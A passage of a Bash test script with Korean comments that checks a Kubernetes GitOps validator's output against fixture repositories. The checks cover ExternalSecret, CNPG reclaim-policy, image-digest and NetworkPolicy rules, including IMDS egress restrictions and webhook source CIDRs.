  "+[FAIL] 3.2 ES-② — secrets/monitoring/externalsecret.yaml ExternalSecret/monitoring/grafana-cloud-credentials: 위치 'secrets/monitoring/externalsecret.yaml'는 store vault-platform 이어야 함(현재 vault-data)" \
  "+[FAIL] 3.1 ES-① — secrets/monitoring/externalsecret.yaml ExternalSecret/monitoring/grafana-cloud-credentials-kvprefix: remoteRef.key 'kv/platform/grafana-cloud' 정규식 위반" \
  "+[FAIL] 3.2 ES-② — secrets/monitoring/externalsecret.yaml ExternalSecret/monitoring/grafana-cloud-credentials-kvprefix: 위치 'secrets/monitoring/externalsecret.yaml'의 key 'kv/platform/grafana-cloud'는 'platform/' 접두여야 함" \
  "-ExternalSecret/monitoring/grafana-cloud-credentials: 위치 'secrets/monitoring/externalsecret.yaml'의 key" \
  "-ExternalSecret/monitoring/grafana-cloud-credentials-kvprefix: 위치 'secrets/monitoring/externalsecret.yaml'는 store" \
  '-[FAIL] 3.0' '-[PASS] 3 ES'
run_case es-3-data-store "$FIX/es-3-data-store" 1 \
  "+[FAIL] 3.3 ES-③ — platform/authentik/externalsecrets.yaml ExternalSecret/identity/authentik-bad-store: 위치 'platform/authentik/externalsecrets.yaml'의 store 'vault-dev' 불허" \
  "+[FAIL] 3.3 ES-③ — platform/authentik/externalsecrets.yaml ExternalSecret/identity/authentik-bad-prefix: vault-data key 'dev/authentik/identity-admin'는 열거 접두 밖"
run_case es-4-ca-mirror "$FIX/es-4-ca-mirror" 1 \
  "+[FAIL] 3.4 ES-④ — platform/cnpg-databases/ca-mirror.yaml ExternalSecret/jt-dev/pg-main-ca-datafrom: k8s-data-ca에 dataFrom 금지" \
  "+ExternalSecret/jt-prod/pg-main-ca-key: k8s-data-ca key 'pg-main-ca' property='ca.key' (ca.crt만)" \
  "+ExternalSecret/identity/pg-main-server: k8s-data-ca key 'pg-main-server' 불허"
run_case es-5-migrate-envfrom "$FIX/es-5-migrate-envfrom" 1 \
  "+[FAIL] 3.5 ES-⑤ — apps/identity-admin/base/workloads.yaml Deployment/jt-dev/identity-admin: Secret 'identity-admin-migrate' 참조 금지" \
  "+[FAIL] 3.5 ES-⑤ — apps/identity-admin/base/workloads.yaml CronJob/jt-dev/identity-admin-cleanup: Secret 'identity-admin-migrate' 참조 금지" \
  '-Job/jt-dev/identity-admin-migrate-job'
run_case es-6-automount "$FIX/es-6-automount" 1 \
  "+[FAIL] 3.6 ES-⑥ — apps/identity-admin/base/deployment.yaml Deployment/jt-dev/identity-admin: automountServiceAccountToken: false 필요(현재 null)" \
  "+[FAIL] 3.6 ES-⑥ — platform/cloudflared/deployment.yaml Deployment/cloudflared/cloudflared: automountServiceAccountToken: false 필요(현재 true)" \
  '-platform/vault/deployment.yaml'
run_case es-7-workers-path "$FIX/es-7-workers-path" 1 \
  "+[FAIL] 3.7 ES-⑦ — apps/identity-admin/base/externalsecret-env.yaml ExternalSecret/-/identity-admin-env: apps/**의 key 'dev/access/service-token'는 Workers 전용 경로" \
  "+key 'dev/web/session'는 Workers 전용 경로"

# --- 3.8 CNPG-retain(T054 · 계약 §validate.yml 3 「(2026-10-14 T054) CNPG 데이터 보존」) ----------------------------------------------------
#   postgresql.cnpg.io Database: spec.ensure ≠ absent · spec.databaseReclaimPolicy: retain 명시 / DatabaseRole: spec.databaseRoleReclaimPolicy: retain 명시 —
#   원본 파일 + kustomize 렌더. 모든 트리가 부분 트리다(exit 1은 판정 근거가 아니다 — 머리 주석). 근거 = `+[FAIL] 3.8 CNPG-retain — …` 고유 단언 +
#   그룹 PASS 줄 부재 `-[PASS] 3.8 CNPG-retain` + 결함 없는 이웃 객체가 찍히지 않는다는 `-…` 음성 단언(격리). 단언은 원본 라벨로 건다(kustomize 없어도
#   성립) — render만 렌더 라벨이다(kustomize 없으면 SKIP이 정답 · 5.6 render 관례). yq만 쓴다(helm·네트워크 불필요).
#   pass    : ensure 생략(= present) · ensure: present · 따옴표 "retain" · 다른 API 그룹의 kind: Database(대상 밖) → PASS 줄을 개수까지 단언
#             (원본 2 · 렌더 2 — kustomize 없으면 렌더 0)
#   absent  : Database ensure: absent(reclaim은 retain) → FAIL · 이웃 present는 찍히지 않는다
#   delete  : Database reclaim delete · Retain(대소문자 — 글자 그대로 retain만) · DatabaseRole reclaim delete → 각각 FAIL · 이웃 retain은 찍히지 않는다
#   missing : Database reclaim 생략 · null(~) · spec 없음 · DatabaseRole reclaim 생략 · 다른 kind의 필드(databaseReclaimPolicy)만 적음 → 각각 FAIL
#   render  : 원본은 전부 present·retain인데 kustomization patches가 렌더에서만 delete · absent로 바꾼다 → 렌더 라벨로만 FAIL(원본 라벨 FAIL 없음 =
#             렌더까지 본다는 증명)
#   alias   : 별칭(`ensure: *state`) · 병합 키(`<<: *ext`)로 숨긴 absent → explode(.) 뒤 판정이라 원본 라벨로 FAIL(풀지 않으면 값이 `*state` · 없음으로
#             읽혀 통과한다 — 2026-10-15 실측)
CNPG_DB='platform/cnpg-databases/databases.yaml'
CNPG_ROLE='platform/cnpg-databases/databaseroles.yaml'
cnpg_pass_asserts=('-[FAIL] 3.8 CNPG-retain')
if command -v kustomize >/dev/null 2>&1; then
  cnpg_pass_asserts+=('+[PASS] 3.8 CNPG-retain — postgresql.cnpg.io Database 4개(원본 2 · 렌더 2): ensure ≠ absent · databaseReclaimPolicy: retain 명시 · DatabaseRole 4개(원본 2 · 렌더 2): databaseRoleReclaimPolicy: retain 명시')
else
  cnpg_pass_asserts+=('+[PASS] 3.8 CNPG-retain — postgresql.cnpg.io Database 2개(원본 2 · 렌더 0): ensure ≠ absent · databaseReclaimPolicy: retain 명시 · DatabaseRole 2개(원본 2 · 렌더 0): databaseRoleReclaimPolicy: retain 명시')
fi
run_case cnpg-retain-pass "$FIX/cnpg-retain/pass" 1 "${cnpg_pass_asserts[@]}"
run_case cnpg-retain-absent "$FIX/cnpg-retain/absent" 1 \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-gone: spec.ensure: absent — 인스턴스 매니저가 reclaim과 무관하게 DROP DATABASE" \
  "-$CNPG_DB Database/data/pg-main-keep" "-$CNPG_ROLE DatabaseRole/data/" '-[PASS] 3.8 CNPG-retain'
run_case cnpg-retain-delete "$FIX/cnpg-retain/delete" 1 \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-drop: spec.databaseReclaimPolicy 'delete'(태그 !!str) ≠ retain — CR 삭제(revert · Application cascade 포함)가 DROP DATABASE가 된다" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-case: spec.databaseReclaimPolicy 'Retain'(태그 !!str) ≠ retain" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_ROLE DatabaseRole/data/pg-main-drop-owner: spec.databaseRoleReclaimPolicy 'delete'(태그 !!str) ≠ retain — CR 삭제(revert · Application cascade 포함)가 DROP ROLE이 된다" \
  "-$CNPG_ROLE DatabaseRole/data/pg-main-keep-owner" '-[PASS] 3.8 CNPG-retain'
run_case cnpg-retain-missing "$FIX/cnpg-retain/missing" 1 \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-implicit: spec.databaseReclaimPolicy 없음 — retain을 명시해야 한다(CRD 기본값도 retain이지만 생략을 허용하면 기본값 변경·오타가 조용히 통과한다)" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-nullpolicy: spec.databaseReclaimPolicy ''(태그 !!null) ≠ retain" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-nospec: spec 없음 — reclaim policy를 판정할 수 없다(fail-closed)" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_ROLE DatabaseRole/data/pg-main-implicit-owner: spec.databaseRoleReclaimPolicy 없음 — retain을 명시해야 한다" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_ROLE DatabaseRole/data/pg-main-wrongfield-owner: spec.databaseRoleReclaimPolicy 없음" \
  '-[PASS] 3.8 CNPG-retain'
cnpg_render_asserts=()
if command -v kustomize >/dev/null 2>&1; then
  cnpg_render_asserts+=("+[FAIL] 3.8 CNPG-retain — platform/cnpg-databases (rendered) Database/data/pg-main-alpha: spec.databaseReclaimPolicy 'delete'(태그 !!str) ≠ retain" \
    "+[FAIL] 3.8 CNPG-retain — platform/cnpg-databases (rendered) Database/data/pg-main-beta: spec.ensure: absent" \
    "+[FAIL] 3.8 CNPG-retain — platform/cnpg-databases (rendered) DatabaseRole/data/pg-main-alpha-owner: spec.databaseRoleReclaimPolicy 'delete'(태그 !!str) ≠ retain" \
    "-$CNPG_DB Database/" "-$CNPG_ROLE DatabaseRole/" '-[PASS] 3.8 CNPG-retain')
else
  cnpg_render_asserts+=('+[SKIP] 1 KUST — 도구 없음(kustomize)')
fi
run_case cnpg-retain-render "$FIX/cnpg-retain/render" 1 "${cnpg_render_asserts[@]}"
run_case cnpg-retain-alias "$FIX/cnpg-retain/alias" 1 \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-alias: spec.ensure: absent" \
  "+[FAIL] 3.8 CNPG-retain — $CNPG_DB Database/data/pg-main-merge: spec.ensure: absent" \
  "-$CNPG_ROLE DatabaseRole/data/" '-[PASS] 3.8 CNPG-retain'

# --- 이미지 -------------------------------------------------------------------
run_case img-newtag "$FIX/img-newtag" 1 \
  "+[FAIL] 4a IMG-newTag — apps/identity-admin/overlays/dev/kustomization.yaml images[ghcr.io/joshua92y/identity-admin]: newTag='v1.2.3' 금지" \
  "+images[ghcr.io/joshua92y/relay]: digest 'sha256:abc' 형식 오류"
run_case img-platform-digest "$FIX/img-platform-digest" 1 \
  "+[WARN] 4b IMG-platform-digest — platform/cloudflared/deployment.yaml: image 'cloudflare/cloudflared:2026.1.0'에 @sha256 digest 없음" \
  '-[FAIL] 4b' "-image 'busybox:1.37@sha256" \
  '+[PASS] 4b IMG-platform-digest — platform/** image: 줄 2개 중 digest 없는 줄 1개(경고만)'

# --- 4a IMG-entry: images 항목마다 name · digest(T047 G4c · 계약 §이미지·승격 「(T047) 항목마다 name과 digest」) ---------------------------
# 모든 트리가 부분 트리다 — exit 1은 무관한 FAIL로도 나므로 판정 근거가 아니다. 근거는 하위 코드의 `+[FAIL] 4a IMG-…` 단언, 그룹 PASS 줄이 없다는
# `-[PASS] 4a IMG-entry`, 그리고 그 트리의 결함이 다른 새 코드로 번지지 않는다는 `-[FAIL] 4a IMG-…`다. 기존 4a IMG-newTag의 줄(newTag · 형식 오류)은
# 그대로 나오고 새 코드는 그것을 다시 찍지 않는다 — 기존 줄이 나와야 하는 곳은 `+[FAIL] 4a IMG-newTag`로, 그룹이 서로 독립인 것은 mixed의
# `+[PASS] 4a IMG-newTag`로 짚는다. yq만 쓴다(helm·네트워크 불필요). "통과해야 하는 것"은 pass(항목 있음)와 none(대상 없음) 두 트리다.
IE='apps/demo/overlays/dev/kustomization.yaml images'
IE_ALL=('-[FAIL] 4a IMG-name' '-[FAIL] 4a IMG-digest' '-[FAIL] 4a IMG-keys' '-[FAIL] 4a IMG-shape')
ie_others() { # <이 트리가 거는 새 코드…(예: IMG-digest)> — 그 밖의 새 코드 FAIL이 없고 그룹 PASS 줄도 없다는 음성 단언 목록 → 전역 IE_NEG
  local a c keep
  IE_NEG=('-[PASS] 4a IMG-entry')
  for a in "${IE_ALL[@]}"; do
    keep=1
    for c in "$@"; do [[ $a == "-[FAIL] 4a $c" ]] && keep=0; done
    [[ $keep == 0 ]] || IE_NEG+=("$a")
  done
}
#   digest: 없음(digest 줄을 지운 모양) · "" · null · false · "-"(기존 추출이 '없음'과 같은 '-'로 읽던 값) · 따옴표 없는 숫자(형식 오류 —
#     기존 4a IMG-newTag가 찍고 IMG-digest는 다시 찍지 않는다). ""는 기존 코드도 형식 오류로 찍는다(기존 줄은 바꾸지 않는다)
ie_others IMG-digest
run_case img-entry-digest "$FIX/img-entry/digest" 1 \
  "+[FAIL] 4a IMG-digest — $IE #1 'ghcr.io/joshua92y/demo-a': digest 없음 — 이미지 고정이 풀린다" \
  "+[FAIL] 4a IMG-digest — $IE #2 'ghcr.io/joshua92y/demo-b': digest가 빈 값 — 이미지 고정이 풀린다" \
  "+[FAIL] 4a IMG-digest — $IE #3 'ghcr.io/joshua92y/demo-c': digest가 빈 값(null)" \
  "+[FAIL] 4a IMG-digest — $IE #4 'ghcr.io/joshua92y/demo-d': digest false(태그 !!bool) — 문자열 sha256:<64 hex>가 아니다" \
  "+[FAIL] 4a IMG-digest — $IE #5 'ghcr.io/joshua92y/demo-e': digest \"-\"(태그 !!str) — 문자열 sha256:<64 hex>가 아니다" \
  "+[FAIL] 4a IMG-newTag — apps/demo/overlays/dev/kustomization.yaml images[ghcr.io/joshua92y/demo-b]: digest '' 형식 오류" \
  "+[FAIL] 4a IMG-newTag — apps/demo/overlays/dev/kustomization.yaml images[ghcr.io/joshua92y/demo-f]: digest '12345' 형식 오류" \
  "-[FAIL] 4a IMG-digest — $IE #6" \
  "${IE_NEG[@]}"
#   name: 없음 · "" · 정수 · 목록. 문자열 "-"(#5)는 통과 — 기존 추출은 name이 없을 때 '-'를 채웠다("없음"과 "값이 '-'"를 구분하는지 본다)
ie_others IMG-name
run_case img-entry-name "$FIX/img-entry/name" 1 \
  "+[FAIL] 4a IMG-name — $IE #1: name 없음" \
  "+[FAIL] 4a IMG-name — $IE #2: name이 빈 값" \
  "+[FAIL] 4a IMG-name — $IE #3: name이 문자열이 아니다(태그 !!int)" \
  "+[FAIL] 4a IMG-name — $IE #4: name이 문자열이 아니다(태그 !!seq)" \
  "-[FAIL] 4a IMG-name — $IE #5" \
  "${IE_NEG[@]}"
#   keys: tagSuffix · 오타 digset(digest도 없어진다 — IMG-digest 함께) · newTag: ~(기존 코드가 '없음'으로 읽어 찍지 않는 newTag) · digest 키 중복 ·
#     newTag: v1(기존 4a IMG-newTag가 찍는다 — IMG-keys는 다시 찍지 않는다). 중복의 뒤 값은 형식이 맞다 — IMG-digest는 #2 말고 걸리지 않는다
ie_others IMG-keys IMG-digest
run_case img-entry-keys "$FIX/img-entry/keys" 1 \
  "+[FAIL] 4a IMG-keys — $IE #1 'ghcr.io/joshua92y/demo-a': 키 [\"tagSuffix\"] — 항목의 키는 {name, newName, digest}만" \
  "+[FAIL] 4a IMG-keys — $IE #2 'ghcr.io/joshua92y/demo-b': 키 [\"digset\"]" \
  "+[FAIL] 4a IMG-digest — $IE #2 'ghcr.io/joshua92y/demo-b': digest 없음" \
  "+[FAIL] 4a IMG-keys — $IE #3 'ghcr.io/joshua92y/demo-c': 키 [\"newTag\"]" \
  "+[FAIL] 4a IMG-keys — $IE #4 'ghcr.io/joshua92y/demo-d': 키 중복 [\"digest\"]" \
  "+[FAIL] 4a IMG-newTag — apps/demo/overlays/dev/kustomization.yaml images[ghcr.io/joshua92y/demo-e]: newTag='v1' 금지" \
  "-[FAIL] 4a IMG-keys — $IE #5" \
  "-[FAIL] 4a IMG-digest — $IE #1" "-[FAIL] 4a IMG-digest — $IE #3" "-[FAIL] 4a IMG-digest — $IE #4" "-[FAIL] 4a IMG-digest — $IE #5" \
  "${IE_NEG[@]}"
#   shape(fail-closed): images가 맵 · images가 문자열 · 문자열 항목과 별칭 항목(앵커를 단 맵 #2는 걸리지 않는다) · 문서가 문자열 · 문서가 목록(yq 실패)
IS='apps/shape-'
ie_others IMG-shape
run_case img-entry-shape "$FIX/img-entry/shape" 1 \
  "+[FAIL] 4a IMG-shape — ${IS}map/overlays/dev/kustomization.yaml: images가 목록이 아니다(map · 태그 !!map)" \
  "+[FAIL] 4a IMG-shape — ${IS}scalar/overlays/dev/kustomization.yaml: images가 목록이 아니다(scalar · 태그 !!str)" \
  "+[FAIL] 4a IMG-shape — ${IS}entry/overlays/dev/kustomization.yaml images #1: 항목이 맵이 아니다(scalar · 태그 !!str)" \
  "+[FAIL] 4a IMG-shape — ${IS}entry/overlays/dev/kustomization.yaml images #3: 항목이 맵이 아니다(alias · 태그 -)" \
  "+[FAIL] 4a IMG-shape — ${IS}strdoc/overlays/dev/kustomization.yaml: 문서가 맵이 아니다(scalar · 태그 !!str)" \
  "+[FAIL] 4a IMG-shape — ${IS}seqdoc/overlays/dev/kustomization.yaml: yq 추출 실패" \
  "-${IS}entry/overlays/dev/kustomization.yaml images #2" \
  "${IE_NEG[@]}"
#   skipped: 기존 4a IMG-newTag가 통째로 건너뛰는 항목(name: "") — newTag와 틀린 digest가 있어도 기존 코드는 아무것도 찍지 않는다(음성 단언으로 고정).
#     새 판정이 name · digest(형식 — 기존 코드가 보지 않았으므로 여기서 찍는다) · 키(newTag — 같은 이유)를 모두 찍는다
ie_others IMG-name IMG-digest IMG-keys
run_case img-entry-skipped "$FIX/img-entry/skipped" 1 \
  "+[FAIL] 4a IMG-name — $IE #1: name이 빈 값" \
  "+[FAIL] 4a IMG-digest — $IE #1: digest \"sha256:abc\"(태그 !!str) — 문자열 sha256:<64 hex>가 아니다" \
  "+[FAIL] 4a IMG-keys — $IE #1: 키 [\"newTag\"]" \
  '-[FAIL] 4a IMG-newTag' '+[PASS] 4a IMG-newTag — kustomization images 0개 항목 newTag 없음' \
  "${IE_NEG[@]}"
#   mixed: 정상 #1·#3 사이의 digest 없는 #2 — #2만 걸리고 그룹 PASS 줄이 없다. 기존 4a IMG-newTag 그룹은 그대로 PASS다(newTag 없음)
ie_others IMG-digest
run_case img-entry-mixed "$FIX/img-entry/mixed" 1 \
  "+[FAIL] 4a IMG-digest — $IE #2 'ghcr.io/joshua92y/demo-b': digest 없음" \
  "-$IE #1" "-$IE #3" \
  '+[PASS] 4a IMG-newTag — kustomization images 3개 항목 newTag 없음' \
  "${IE_NEG[@]}"
#   pass(경계): name + digest · name + newName + digest(키 순서 무관) — 그룹 PASS 줄을 개수까지 단언한다
run_case img-entry-pass "$FIX/img-entry/pass" 1 \
  '+[PASS] 4a IMG-entry — kustomization images 3개 항목(kustomization 2개): 항목마다 name(문자열)·digest 있음 · 키 ⊆ {name, newName, digest}' \
  '+[PASS] 4a IMG-newTag — kustomization images 3개 항목 newTag 없음' \
  '-[FAIL] 4a'
#   none(경계): images: 뒤가 빈 값(null) · images: [] · images 키 없음 · 끝의 `---` 뒤 빈 문서 — 항목 0개 = 대상 없음(null은 없는 것과 같이 읽는다 ·
#     빈 문서는 "맵이 아닌 문서"가 아니다)
run_case img-entry-none "$FIX/img-entry/none" 1 \
  '+[PASS] 4a IMG-entry — kustomization images 항목 0개 — 대상 없음' \
  '+[PASS] 4a IMG-newTag — kustomization images 0개 항목 newTag 없음' \
  '-[FAIL] 4a'

# --- 정책 ---------------------------------------------------------------------
run_case pol-ns-set "$FIX/pol-ns-set" 1 \
  "+[FAIL] 5.1 POL-ns — Namespace 'reloader' 누락(계약 표 14개)" \
  "+[FAIL] 5.1 POL-ns — Namespace 'observability'는 계약 표에 없음(초과)" \
  "+[FAIL] 5.1 POL-ns — Namespace 'argocd' 중복 선언"
run_case pol-policy-set "$FIX/pol-policy-set" 1 \
  "+[FAIL] 5.2 POL-set — ns 'argocd'에 정책 'default-deny' 없음" \
  "+[FAIL] 5.2 POL-set — ns 'kube-system'에 정책 'deny-imds' 없음" \
  "+[FAIL] 5.2 POL-set — 정책 'deny-imds'은 kube-system 전용 — ns 'jt-dev'에 있으면 안 됨" \
  "+[FAIL] 5.2 POL-set — 정책 'allow-imds'은 vault 전용 — ns 'identity'에 있으면 안 됨" \
  "+NetworkPolicy/default-deny: metadata.namespace 없음"
run_case pol-egress-ipblock "$FIX/pol-egress-ipblock" 1 \
  "+[FAIL] 5.3 POL-egress-ports — platform/policies/policies.yaml NetworkPolicy/jt-dev/allow-egress-all ipBlock 0.0.0.0/0: ports 없음" \
  "+[FAIL] 5.3 POL-egress-except — platform/policies/policies.yaml NetworkPolicy/jt-dev/allow-egress-443 ipBlock 0.0.0.0/0: except 누락 → 10.0.0.0/8 172.16.0.0/12 192.168.0.0/16" \
  "+[FAIL] 5.3 POL-imds — platform/policies/policies.yaml NetworkPolicy/jt-dev/allow-imds-wrong-ns ipBlock 169.254.169.254/32: IMDS 도달은 vault(allow-imds)만 허용" \
  "+[FAIL] 5.3 POL-egress — platform/policies/policies.yaml NetworkPolicy/kube-system/deny-imds ipBlock 10.0.0.0/8: deny-imds는 cidr 0.0.0.0/0 + except 169.254.169.254/32 이어야 함"
# (T098 G-PR1) 5.3 노드 IP /32 목적지의 꼴 — 계약 §외부 매트릭스 `monitoring` → 노드 A·B private IP 9100(node-exporter) 행과 같은 꼴(/32 둘 + ports ·
#   except 없음)은 통과하고, 같은 /32라도 ports가 없으면 · /32가 아닌 대역이면(except 예외는 prefix 32에만) FAIL한다. 이 케이스 전에는 ports 없음과
#   except 누락을 0.0.0.0/0 규칙(pol-egress-ipblock)으로만 고정했다 — /32에서 ports 검사를 건너뛰는 변이 · except 예외를 /24까지 넓히는 변이는
#   어느 케이스에도 걸리지 않았다. 음성: 올바른 꼴의 정책에는 5.3 줄이 없고 · ports 없는 /32 정책에도 except 줄은 없으며 · 그룹 PASS 줄이 없다
run_case pol-egress-node32 "$FIX/pol-egress-node32" 1 \
  "+[FAIL] 5.3 POL-egress-ports — platform/policies/policies.yaml NetworkPolicy/monitoring/allow-egress-node-exporter-noports ipBlock 10.0.7.78/32: ports 없음" \
  "+[FAIL] 5.3 POL-egress-ports — platform/policies/policies.yaml NetworkPolicy/monitoring/allow-egress-node-exporter-noports ipBlock 10.0.10.193/32: ports 없음" \
  "+[FAIL] 5.3 POL-egress-except — platform/policies/policies.yaml NetworkPolicy/monitoring/allow-egress-node-range ipBlock 10.0.0.0/24: except 누락 → 169.254.169.254/32 10.0.0.0/8 172.16.0.0/12 192.168.0.0/16" \
  '-NetworkPolicy/monitoring/allow-egress-node-exporter ipBlock' \
  '-NetworkPolicy/monitoring/allow-egress-node-exporter-noports ipBlock 10.0.7.78/32: except' \
  '-NetworkPolicy/monitoring/allow-egress-node-exporter-noports ipBlock 10.0.10.193/32: except' \
  '-[PASS] 5.3 POL-egress'
run_case pol-port "$FIX/pol-port" 1 \
  "+[FAIL] 5.4 POL-port-table — ns 'vault' 포트 8200(vault): 계약 §포트 출처 각주의 포트가 platform/policies의 ingress ports에 없음" \
  "+[FAIL] 5.4 POL-port-values — platform/vault/kustomization.yaml helm values .server.service.port=8300: 계약 §포트 출처 각주 8200 와 다름" \
  "+[FAIL] 5.4 POL-port-values — platform/vault/kustomization.yaml helm values .server.service.targetPort=8300" \
  "+[WARN] 5.4 POL-port-unknown — platform/vault/kustomization.yaml helm values ui.servicePortHttp=8300: 포트 8300 이(가) ns 'vault'의 정책 포트에 없음" \
  '-helm values server.extraArgs' \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/vault/allow-apiserver-webhook #1: 계약 포트 8200 밖의 ingress 규칙 — ports [8201]" \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/vault/allow-apiserver-webhook: 계약 포트 8200을 가진 ingress 규칙이 없음"
# 5.4a PORT_TABLE 신규 행 `data 8000 cnpg-instance-manager`(T053 선행 — 계약 §포트 출처 각주 "CNPG instance manager 8000")의 red 대조.
#   픽스처 = 긍정 트리 platform/policies 5파일의 사본에서 ingress `data/allow-from-cnpg-operator`(8000)만 뺀 것.
#   data 8000 행만 FAIL하고, 같은 ns의 다른 각주 포트(9187·9404)와 webhook·vault 포트(10250·9443·8200)는 그대로 통과해야 한다(격리 증명).
run_case pol-port-cnpg-8000 "$FIX/pol-port-cnpg-8000" 1 \
  "+[FAIL] 5.4 POL-port-table — ns 'data' 포트 8000(cnpg-instance-manager): 계약 §포트 출처 각주의 포트가 platform/policies의 ingress ports에 없음" \
  "-POL-port-table — ns 'data' 포트 9187" \
  "-POL-port-table — ns 'data' 포트 9404" \
  "-POL-port-table — ns 'vault'" \
  "-POL-port-table — ns 'cnpg-system'" \
  "-POL-port-table — ns 'cert-manager'" \
  "-POL-port-table — ns 'external-secrets'" \
  "-POL-port-table — ns 'jt-" \
  "-POL-port-table — ns 'identity'" \
  "-POL-port-table — ns 'argocd'" \
  "-POL-port-table — ns 'monitoring'" \
  '+[PASS] 5.1 POL-ns' '+[PASS] 5.2 POL-set' '+[PASS] 5.3 POL-egress' '+[PASS] 5.6 POL-webhook-src'
run_case pol-limitrange "$FIX/pol-limitrange" 1 \
  "+[FAIL] 5.5 POL-limitrange — platform/policies/limitrange.yaml LimitRange/jt-dev/defaults[Container]: default.cpu=500m 금지" \
  "+LimitRange/jt-dev/defaults[Container]: max.cpu=2 금지"
# 5.6(set): 출발 ipBlock 집합 · 중복 cidr · peer(ipBlock 아닌 peer·except) · 포트(집합·endPort·계약 밖 규칙)
run_case pol-webhook-src-set "$FIX/pol-webhook-src/set" 1 \
  "+[FAIL] 5.6 POL-webhook-src — platform/policies/policies.yaml NetworkPolicy/external-secrets/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치 — 빠짐 [10.42.0.0/32] 여분 []" \
  "+[FAIL] 5.6 POL-webhook-src — platform/policies/policies.yaml NetworkPolicy/cert-manager/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치 — 빠짐 [] 여분 [10.0.0.10/32, 10.0.0.0/24]" \
  "+[FAIL] 5.6 POL-webhook-src — platform/policies/policies.yaml NetworkPolicy/vault/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치 — 빠짐 [] 여분 [10.42.0.0/32]" \
  "+[FAIL] 5.6 POL-webhook-src — platform/policies/policies.yaml NetworkPolicy/cnpg-system/allow-apiserver-webhook #1: 중복 cidr 10.42.0.0/32" \
  "+[FAIL] 5.6 POL-webhook-peer — platform/policies/policies.yaml NetworkPolicy/cert-manager/allow-apiserver-webhook #1: ipBlock에 except 1개 금지" \
  "+[FAIL] 5.6 POL-webhook-peer — platform/policies/policies.yaml NetworkPolicy/cnpg-system/allow-apiserver-webhook #1: from에 ipBlock 아닌 peer 1개" \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/cnpg-system/allow-apiserver-webhook #1: endPort 1개 금지" \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/external-secrets/allow-apiserver-webhook #2: 계약 포트 10250 밖의 ingress 규칙 — ports 없음(전 포트 개방)" \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/vault/allow-apiserver-webhook #1: ports 집합 [8200,8201] ≠ 계약 포트 {8200}" \
  '-NetworkPolicy/cnpg-system/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치'
# 5.6(shape): 혼합 peer · 한 문자열 cidr · 문자열 포트 · protocol / 표 밖 ns의 동명 정책은 5.2 EXCLUSIVE가 잡는다
run_case pol-webhook-src-shape "$FIX/pol-webhook-src/shape" 1 \
  "+[FAIL] 5.6 POL-webhook-peer — platform/policies/policies.yaml NetworkPolicy/cert-manager/allow-apiserver-webhook #1: from에 ipBlock 아닌 peer 1개" \
  "+[FAIL] 5.6 POL-webhook-src — platform/policies/policies.yaml NetworkPolicy/external-secrets/allow-apiserver-webhook #1: cidr 값 형식 위반 [10.0.7.78/32,10.42.0.0/32]" \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/cnpg-system/allow-apiserver-webhook #1: 정수가 아닌 port 1개" \
  "+[FAIL] 5.6 POL-webhook-port — platform/policies/policies.yaml NetworkPolicy/vault/allow-apiserver-webhook #1: protocol [UDP] ≠ TCP" \
  "+[FAIL] 5.6 POL-webhook-src — platform/policies/policies.yaml NetworkPolicy/vault/allow-apiserver-webhook #1: cidr 값 형식 위반 — 순수 ipBlock peer 2개인데 파싱된 cidr 1개" \
  "+[FAIL] 5.2 POL-set — 정책 'allow-apiserver-webhook'은 cert-manager,external-secrets,cnpg-system,vault 전용 — ns 'data'에 있으면 안 됨" \
  '-NetworkPolicy/cert-manager/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치' \
  '-NetworkPolicy/external-secrets/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치'
# 5.6(render): 원본은 정확하지만 kustomize patches가 렌더에서 출발지를 넓히는 경우(kustomize 없으면 SKIP이 정답)
webhook_render_asserts=()
if command -v kustomize >/dev/null 2>&1; then
  webhook_render_asserts+=("+[FAIL] 5.6 POL-webhook-src — platform/policies (rendered) NetworkPolicy/external-secrets/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치 — 빠짐 [] 여분 [0.0.0.0/0]" \
    '-platform/policies/policies.yaml NetworkPolicy/external-secrets/allow-apiserver-webhook #1: 출발 ipBlock 집합 불일치')
else
  webhook_render_asserts+=('+[SKIP] 1 KUST — 도구 없음(kustomize)')
fi
run_case pol-webhook-src-render "$FIX/pol-webhook-src/render" 1 "${webhook_render_asserts[@]}"
# 5.6(render-shape): 렌더에서 ns를 옮기거나 이름을 바꾸거나 kind: List로 숨긴 경우(원본 파일 기준 검사는 통과한다)
webhook_shape_asserts=()
if command -v kustomize >/dev/null 2>&1; then
  webhook_shape_asserts+=("+[FAIL] 5.6 POL-webhook-src — platform/policies (rendered) NetworkPolicy/monitoring/allow-apiserver-webhook: 표 밖 ns(렌더 결과에만 보인다" \
    "+[FAIL] 5.6 POL-webhook-src — platform/policies (rendered) NetworkPolicy/data/allow-apiserver-webhook: 표 밖 ns(렌더 결과에만 보인다" \
    "+[FAIL] 5.6 POL-webhook-src — platform/policies (rendered): ns 'cnpg-system'에 allow-apiserver-webhook 없음" \
    "+[FAIL] 5.6 POL-webhook-src — platform/policies (rendered): ns 'external-secrets'에 allow-apiserver-webhook 없음" \
    '-platform/policies/policies.yaml NetworkPolicy/cert-manager/allow-apiserver-webhook')
else
